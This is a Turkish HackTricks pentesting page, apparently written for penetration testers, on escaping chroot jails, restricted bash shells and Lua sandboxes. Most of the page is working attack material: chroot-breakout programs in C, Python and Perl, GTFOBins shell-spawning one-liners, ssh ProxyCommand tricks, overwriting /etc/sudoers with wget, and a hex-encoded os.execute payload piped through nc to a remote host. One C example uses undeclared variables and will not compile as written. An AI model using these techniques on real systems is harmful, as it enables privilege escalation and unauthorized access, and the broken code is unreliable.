# <span class="translation-source-anchor" id="jailsten-kaçış"></span><span class="translation-source-anchor" id="escaping-from-jails"></span>Hapishanelerden Kaçış

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**Şurada ara** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **"Shell" özelliğine sahip herhangi bir ikiliyi çalıştırabiliyorsanız**

## <span class="translation-source-anchor" id="chroot-escapes"></span>Chroot'tan Kaçışlar

[Wikipedia](https://en.wikipedia.org/wiki/Chroot#Limitations)'dan: chroot mekanizması, ayrıcalıklı (**yetkili** ) (**root**) **kullanıcıların** kasıtlı müdahalelerine karşı koruma sağlamak için **tasarlanmamıştır** . Çoğu sistemde chroot bağlamları düzgün biçimde iç içe geçmez ve yeterli ayrıcalıklara **sahip chroot'lanmış programlar, dışarı çıkmak için ikinci bir chroot gerçekleştirebilir**.\
Genellikle bu, kaçmak için chroot içinde root olmanız gerektiği anlamına gelir.<sup>[[4]](#references)</sup>

> [!TIP]
> [**chw00t**](https://github.com/earthquake/chw00t) **aracı** , aşağıdaki senaryolardan yararlanmak ve `chroot`'tan kaçmak için oluşturulmuştur.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + Çalışma Dizini

> [!WARNING]
> Bir chroot içinde **root** iseniz, **başka bir chroot** oluşturarak **kaçabilirsiniz** . Bunun nedeni, iki chroot'un (Linux'ta) bir arada bulunamamasıdır. Bu nedenle bir klasör oluşturup ardından **onun dışında** olacak şekilde bu yeni klasörde **yeni bir chroot** oluşturursanız, artık **yeni chroot'un dışında** olursunuz ve dolayısıyla dosya sisteminde bulunursunuz.
>
> Bunun nedeni, chroot'un genellikle çalışma dizininizi belirtilen dizine TAŞIMAMASIDIR; bu nedenle bir chroot oluşturabilirsiniz ancak onun dışında kalabilirsiniz.<sup>[[4]](#references)[[5]](#references)</sup>

Genellikle chroot hapishanesinde `chroot` ikilisini bulamazsınız, ancak bir ikiliyi **derleyebilir, yükleyebilir ve çalıştırabilirsiniz** :

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + Kaydedilmiş FD

> [!WARNING]
> Bu, önceki duruma benzer; ancak bu durumda **saldırgan geçerli dizine ait bir dosya tanımlayıcısını saklar** ve ardından **yeni bir klasörde chroot oluşturur**. Son olarak, chroot'un **dışında** bulunan o **FD'ye** **erişimi** olduğundan, ona erişir ve **kaçar**.<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + Fork + UDS (Unix Alan Soketleri)

> [!WARNING]
> FD, Unix Alan Soketleri üzerinden aktarılabilir; dolayısıyla:
>
> - Bir alt süreç oluşturun (fork)
> - Ebeveyn ve alt sürecin iletişim kurabilmesi için UDS oluşturun
> - chroot’u farklı bir klasörde alt süreç olarak çalıştırın
> - Üst süreçte, yeni alt sürecin chroot dizininin dışında bulunan bir klasör için FD oluşturun
> - Bu FD’yi UDS kullanarak alt sürece iletin
> - Alt süreç bu FD’ye chdir yapar ve FD kendi chroot dizininin dışında olduğundan hapisten kaçar.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="root--mount"></span>Root + Bağla

> [!WARNING]
>
> - Kök aygıtı (/) chroot içindeki bir dizine bağlama
> - Bu dizine chroot yapma
>
> Bu, Linux’ta mümkündür.<sup>[[5]](#references)</sup>

### Root + /proc

> [!WARNING]
>
> - procfs’yi chroot içindeki bir dizine bağlayın (henüz bağlanmadıysa)
> - Farklı bir root/cwd girdisi olan bir PID arayın; örneğin: /proc/1/root
> - Bu girdiye chroot yapın.<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="root--fork"></span>Root(?) + Çatalla

> [!WARNING]
>
> - Bir fork (alt süreç) oluşturun, dosya sisteminde daha derindeki farklı bir klasöre chroot yapın ve o dizine geçin
> - Üst süreçten, alt sürecin bulunduğu klasörü alt süreçlerin chroot dizininin öncesindeki bir klasöre taşıyın
> - Bu alt süreç kendisini chroot dizininin dışında bulacaktır.<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - Bir sürecin `ptrace` ile bağlanıp bağlanamayacağı kimlik bilgilerine, yeteneklere ve Yama gibi etkin güvenlik modüllerine bağlıdır; bu nedenle aynı kullanıcıyla hata ayıklama, sistem ilkeleri tarafından kısıtlanabilir.<sup>[[8]](#references)</sup>
> - Bağlanmaya izin veriliyorsa bir sürece ptrace ile bağlanıp içinde shellcode çalıştırabilirsiniz ([bu örneğe bakın](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)).<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Bash Hapishaneleri

### <span class="translation-source-anchor" id="enumeration"></span>Numaralandırma

Hapishane hakkında bilgi alın:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="pathi-değiştirme"></span><span class="translation-source-anchor" id="modify-path"></span>PATH’i değiştirin

PATH ortam değişkenini değiştirip değiştiremeyeceğinizi kontrol edin.<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="vim-kullanma"></span><span class="translation-source-anchor" id="using-vim"></span>vim kullanımı

Vim kullanılabiliyorsa, `shell` seçeneğini çalıştırabileceğiniz bir kabuğa ayarlayın ve `:shell` komutunu çağırın.<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagerlar-ve-help-viewerlar"></span><span class="translation-source-anchor" id="pagers-and-help-viewers"></span>Sayfalayıcılar ve yardım görüntüleyicileri

Kısıtlı ortamların çoğunda **sayfalayıcılar** veya **yardım görüntüleyicileri** kullanılabilir durumda kalır. Bunları kötüye kullanmak, genellikle `PATH` değerini yeniden oluşturmaya çalışmaktan daha hızlıdır.

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

`git` kullanılabiliyorsa `--paginate` seçeneği çıktıyı `less` veya `$PAGER` üzerinden gönderir; bu, sayfalayıcıdan kaçış mümkün olduğunda kullanışlıdır.<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>Yaygın GTFOBins tek satırlık komutları

Hangi ikili dosyalara erişilebildiğini öğrendikten sonra önce bariz kabuk başlatıcılarını deneyin:

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

Bir komutu serbestçe çalıştırmak yerine yalnızca izin verilen bir komuta **argüman ekleyebiliyorsanız** , **GTFOArgs**'ı da kontrol edin.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="script-oluşturma"></span><span class="translation-source-anchor" id="create-script"></span>Betik oluşturma

İçeriği _/bin/bash_ olan çalıştırılabilir bir dosya oluşturup oluşturamayacağınızı kontrol edin

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="ssh-ile-bash-alın"></span><span class="translation-source-anchor" id="get-bash-from-ssh"></span>SSH üzerinden Bash edinme

SSH üzerinden bağlanıyorsanız, sunucudan kısıtlı oturum açma kabuğu yerine çoğu zaman **başka bir programı** çalıştırmasını isteyebilirsiniz.<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

`ssh` yerel olarak izin verilen birkaç ikiliden biriyse, bunun bir **GTFOBin** olarak da kötüye kullanılabileceğini unutmayın; `LocalCommand` ve `ProxyCommand` seçenekleri, yerel olarak yapılandırılmış yardımcı komutları çalıştırır.<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>Bildir

Bash'te nameref, atamaları başka bir değişkene yönlendirirken `BASH_CMDS`'a bir öğe eklemek, bu komutu Bash'in dahili komut karma tablosuna ekler.<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

Wget'in `-O` seçeneği, indirilen içeriği belirtilen çıktı dosyasına yazar; bu yol yazılabilirse `/etc/sudoers` gibi bir dosyanın üzerine yazılabilir.<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>Kısıtlı kabuk sarmalayıcıları (`git-shell`, `rssh`, `lshell`)

Bazı ortamlar sizi doğrudan `rbash`'e değil, `git-shell`, `rssh` veya `lshell` gibi **sarmalayıcılara** yönlendirir:

- `git-shell` yalnızca sunucu tarafındaki Git komutlarını ve `~/git-shell-commands/` dizininde bulunan öğeleri kabul eder. Bu dizin varsa, izin verilen özel eylemleri listelemek için `help` komutunu çalıştırın. Buraya **yazabiliyorsanız** , bu dizine bırakılan her çalıştırılabilir dosyaya erişilebilir.<sup>[[3]](#references)</sup>
- `rssh` / `lshell` genellikle yalnızca `scp`, `sftp`, `rsync` veya Git tarzı işlemlere izin verir. Bu durumlarda önce **dosya yazma yöntemlerine** odaklanın: `authorized_keys` dosyasını, bir kabuk başlangıç dosyasını veya yardımcı bir betiği yazılabilir bir konuma yükleyin; ardından `ssh -t ...` ile yeniden bağlanın.
- Sarmalayıcı yalnızca komut satırını filtreliyorsa erişilebilir ikili dosyaları listeleyin, ardından **GTFOBins / GTFOArgs**'a geri dönün.

### <span class="translation-source-anchor" id="other-tricks"></span>Diğer yöntemler

Şunlara da göz atın:

- [**Fireshell Security - Kısıtlı Linux Kabuklarından Kaçış Teknikleri**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS - Kısıtlı Linux Kabuklarından Kaçış**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**Şu sayfa da ilginizi çekebilir:**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Python Kısıtlamalı Ortamları

Aşağıdaki sayfada Python kısıtlamalı ortamlarından kaçışla ilgili ipuçları:


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Lua Kısıtlamalı Ortamları

Bu sayfada, Lua içinde erişebildiğiniz global işlevleri bulabilirsiniz: [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

Standart `load`, `string.char` ve `os.execute` işlevleri, kullanılabilir olduklarında bu kod parçasını oluşturup çalıştırabilir.<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

Bir tablo işlevine nokta gösterimi yerine `rawget` kullanarak da erişilebilir.<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

Bir kitaplık tablosundaki öğeleri sıralamak için `pairs` kullanın.<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

`pairs` işlevinin tablo dizinlerini sıralama düzeni belirtilmemiştir; bu nedenle belirli bir işlevin ilk sırada görünmesine güvenmeyin. Belirli bir işlevi çalıştırmanız gerekiyorsa, farklı Lua ortamlarını yükleyip kitaplıktaki ilk işlevi çağırarak kaba kuvvet saldırısı gerçekleştirebilirsiniz.<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**Etkileşimli Lua kabuğu edinme**: Kısıtlı bir Lua kabuğundaysanız, etkileşimli moda geçen `debug.debug()` işlevini çağırarak yeni (ve umarız kısıtlamasız) bir Lua kabuğu edinebilirsiniz.<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Chw00t: Çeşitli Chroot Çözümlerinden Nasıl Kaçılır (Bucsay Balazs, DeepSec konuşması ve slaytları)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [GNU Bash Başvuru Kılavuzu – Kısıtlı Kabuk](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) – Linux kılavuz sayfası](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t – chroot kaçış aracı](https://github.com/earthquake/chw00t)
- [6] [unix(7) – Linux kılavuz sayfası](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) – Linux kılavuz sayfası](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) – Linux kılavuz sayfası](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell – Vim belgeleri](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Bash Yerleşikleri – GNU Bash Başvuru Kılavuzu](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Bash Değişkenleri – GNU Bash Başvuru Kılavuzu](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [GNU Wget Kılavuzu](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – OpenBSD kılavuz sayfası](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – OpenBSD kılavuz sayfası](https://man.openbsd.org/ssh_config)
- [16] [Lua 5.4 Başvuru Kılavuzu](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs: Argüman Enjeksiyonu İstismar Vektörleri Listesi](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
